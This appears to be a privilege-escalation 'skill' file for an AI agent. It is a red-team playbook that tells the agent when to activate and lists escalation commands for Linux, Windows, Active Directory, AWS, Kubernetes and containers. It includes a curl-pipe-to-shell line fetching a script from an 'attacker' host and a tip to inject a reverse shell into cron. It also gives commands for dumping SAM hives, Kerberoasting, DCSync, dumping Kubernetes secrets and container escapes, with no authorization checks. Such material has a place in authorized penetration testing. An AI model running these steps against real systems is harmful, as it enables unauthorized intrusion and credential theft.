---
name: privilege-escalation
description: Escalate privileges on Linux, Windows, AD, cloud, and containers. Use when the user mentions privesc, escalada, privilege escalation, ESCALERA, root, SYSTEM, admin access, sudo, SUID, token impersonation, or needs to go from low-priv to high-priv on any system.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: privilege-escalation
description: >-
  Escalate privileges on Linux, Windows, AD, cloud, and containers. Use when the
  user mentions privesc, escalada, privilege escalation, ESCALERA, root, SYSTEM,
  admin access, sudo, SUID, token impersonation, or needs to go from low-priv to
  high-priv on any system.
---

# ESCALERA — Privilege Escalation

## Quick Start

```bash
# Linux
curl -L https://attacker/linpeas.sh | sh

# Windows
tools/PEAS/winPEASx64.exe

# AD
tools/SharpCollection/NetFramework_4.5_Any/SharpUp.exe audit
```

## Linux PrivEsc

### Automated Enum

```bash
# linPEAS (comprehensive)
# Upload tools/PEAS/linpeas.sh to target
chmod +x linpeas.sh && ./linpeas.sh | tee linpeas_out.txt

# Quick manual checks
id && whoami && hostname
sudo -l                          # sudo rights
find / -perm -4000 2>/dev/null   # SUID binaries
find / -writable -type f 2>/dev/null | head -50
cat /etc/crontab && ls -la /etc/cron*
env | grep -i pass
ps aux | grep root
getcap -r / 2>/dev/null          # capabilities
```

### Common Vectors

| Vector | Check | Exploit |
|---|---|---|
| Sudo misconfig | `sudo -l` → (ALL) NOPASSWD | `sudo /bin/bash` |
| SUID binary | `find / -perm -4000` | GTFOBins lookup |
| Writable cron | `ls -la /etc/cron*` | Inject reverse shell |
| Kernel exploit | `uname -r` → searchsploit | Compile + run |
| Docker group | `id` → docker | `docker run -v /:/mnt alpine chroot /mnt` |
| Capabilities | `getcap -r /` → cap_setuid | Custom binary |
| Writable PATH | `echo $PATH`, `ls -la` | Hijack called binary |
| Writable /etc/passwd | `ls -la /etc/passwd` | Add root user |
| NFS no_root_squash | `cat /etc/exports` | Mount + create SUID |
| Wildcard injection | Cron with `*` in tar/rsync | `--checkpoint` trick |

### GTFOBins Reference

```bash
# If SUID binary found, check:
# https://gtfobins.github.io/#+suid
# Common: python, perl, find, vim, nmap, bash, env, awk, less, man
```

## Windows PrivEsc

### Automated Enum

```cmd
:: winPEAS
tools\PEAS\winPEASx64.exe

:: SharpUp
tools\SharpCollection\NetFramework_4.5_Any\SharpUp.exe audit

:: Seatbelt
tools\SharpCollection\NetFramework_4.5_Any\Seatbelt.exe -group=all
```

### Common Vectors

| Vector | Check | Exploit |
|---|---|---|
| Unquoted service path | `wmic service get name,pathname` | Place exe in path |
| Writable service binary | `icacls C:\path\service.exe` | Replace with payload |
| AlwaysInstallElevated | `reg query HKLM\...\Installer` | MSI with payload |
| SeImpersonate | `whoami /priv` | SweetPotato/PrintSpoofer |
| SeBackup | `whoami /priv` | Copy SAM + SYSTEM |
| Stored credentials | `cmdkey /list` | `runas /savecred` |
| AutoLogon | `reg query ...WinLogon` | Plaintext password |
| Scheduled tasks | `schtasks /query /fo LIST /v` | Writable task binary |
| DLL hijacking | ProcMon → missing DLLs | Place malicious DLL |
| Token impersonation | Service account + SeImpersonate | Potato family |

### Potato Family (SeImpersonate → SYSTEM)

```cmd
:: SweetPotato (best for modern Windows)
tools\SharpCollection\NetFramework_4.5_Any\SweetPotato.exe -p cmd.exe -a "/c whoami"

:: PrintSpoofer
PrintSpoofer.exe -i -c cmd

:: GodPotato (Windows 2012-2022)
GodPotato.exe -cmd "cmd /c whoami"
```

### SAM/SYSTEM Dump (SeBackup)

```cmd
reg save HKLM\SAM sam.hiv
reg save HKLM\SYSTEM system.hiv
:: Transfer to attacker → pypykatz/secretsdump
```

## Active Directory PrivEsc

### From Domain User → Domain Admin

```bash
# 1. BloodHound — find shortest path
tools/SharpHound/SharpHound.exe -c All --domain domain.local
# Import to BloodHound CE → "Shortest Path to DA"

# 2. Kerberoast (crack service account hashes)
tools/SharpCollection/NetFramework_4.5_Any/Rubeus.exe kerberoast
hashcat -m 13100 hashes.txt rockyou.txt

# 3. AS-REP Roast (no preauth accounts)
tools/SharpCollection/NetFramework_4.5_Any/Rubeus.exe asreproast

# 4. ADCS abuse (certificate templates)
tools/SharpCollection/NetFramework_4.5_Any/Certify.exe find /vulnerable
certipy find -u user -p pass -dc-ip DC_IP

# 5. Constrained delegation
tools/SharpCollection/NetFramework_4.5_Any/Rubeus.exe s4u /impersonateuser:admin

# 6. DCSync (if replication rights)
secretsdump.py domain/user:pass@DC_IP -just-dc-ntlm
```

## Cloud PrivEsc

### AWS

```bash
# Enumerate permissions
aws sts get-caller-identity
aws iam list-attached-user-policies --user-name $(aws sts get-caller-identity --query Arn --output text | cut -d/ -f2)

# Common escalation
# - iam:PassRole + lambda:Create → admin
# - iam:PutUserPolicy → self-attach admin
# - ec2:RunInstances + iam:PassRole → instance with admin role
# - ssm:SendCommand → run on high-priv instance

# Automated
pacu  # Interactive AWS exploitation framework
cloudfox aws --profile default all-checks
```

### Kubernetes

```bash
# Check SA permissions
kubectl auth can-i --list
# Secret extraction
kubectl get secrets -A -o yaml
# Pod escape if privileged
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

## Container Escape

```bash
# Check if in container
cat /proc/1/cgroup | grep -i docker
ls /.dockerenv

# Privileged container → host
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash

# Docker socket mounted
docker -H unix:///var/run/docker.sock run -v /:/mnt alpine chroot /mnt

# CVE-2024-21626 (runc) / CVE-2022-0847 (DirtyPipe)
# Check kernel: uname -r → searchsploit
```

## Decision Tree

```
Got shell? → Check OS
├── Linux
│   ├── sudo -l → GTFOBins
│   ├── SUID → GTFOBins
│   ├── Kernel? → searchsploit
│   └── Docker/LXD group? → mount root
├── Windows
│   ├── whoami /priv → Potato (SeImpersonate)
│   ├── Services → unquoted/writable
│   ├── Stored creds? → runas
│   └── Domain joined? → AD path
└── Cloud/Container
    ├── AWS metadata? → IAM role
    ├── K8s SA? → secrets dump
    └── Privileged? → nsenter
```
